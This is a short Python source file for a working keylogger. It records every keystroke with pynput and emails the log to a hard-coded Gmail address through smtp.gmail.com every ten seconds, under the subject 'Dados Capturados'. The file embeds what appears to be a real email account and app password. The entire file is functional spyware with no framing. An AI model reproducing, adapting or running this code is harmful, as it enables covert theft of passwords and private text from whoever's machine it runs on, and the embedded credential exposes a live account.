from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

ORIGIN_EMAIL = "test.coding244@gmail.com"
DESTINATION_EMAIL = "test.coding244@gmail.com"
EMAIL_PASSWORD = "txffsajthtjqcuyv"


def send_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados Capturados"
        msg['From'] = ORIGIN_EMAIL
        msg['To'] = DESTINATION_EMAIL
        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(ORIGIN_EMAIL, EMAIL_PASSWORD)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar email:", e)

    log = ""

    Timer(10, send_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
    else:
        pass

with keyboard.Listener(on_press=on_press) as listener:
    log = ""
    send_email()
    listener.join()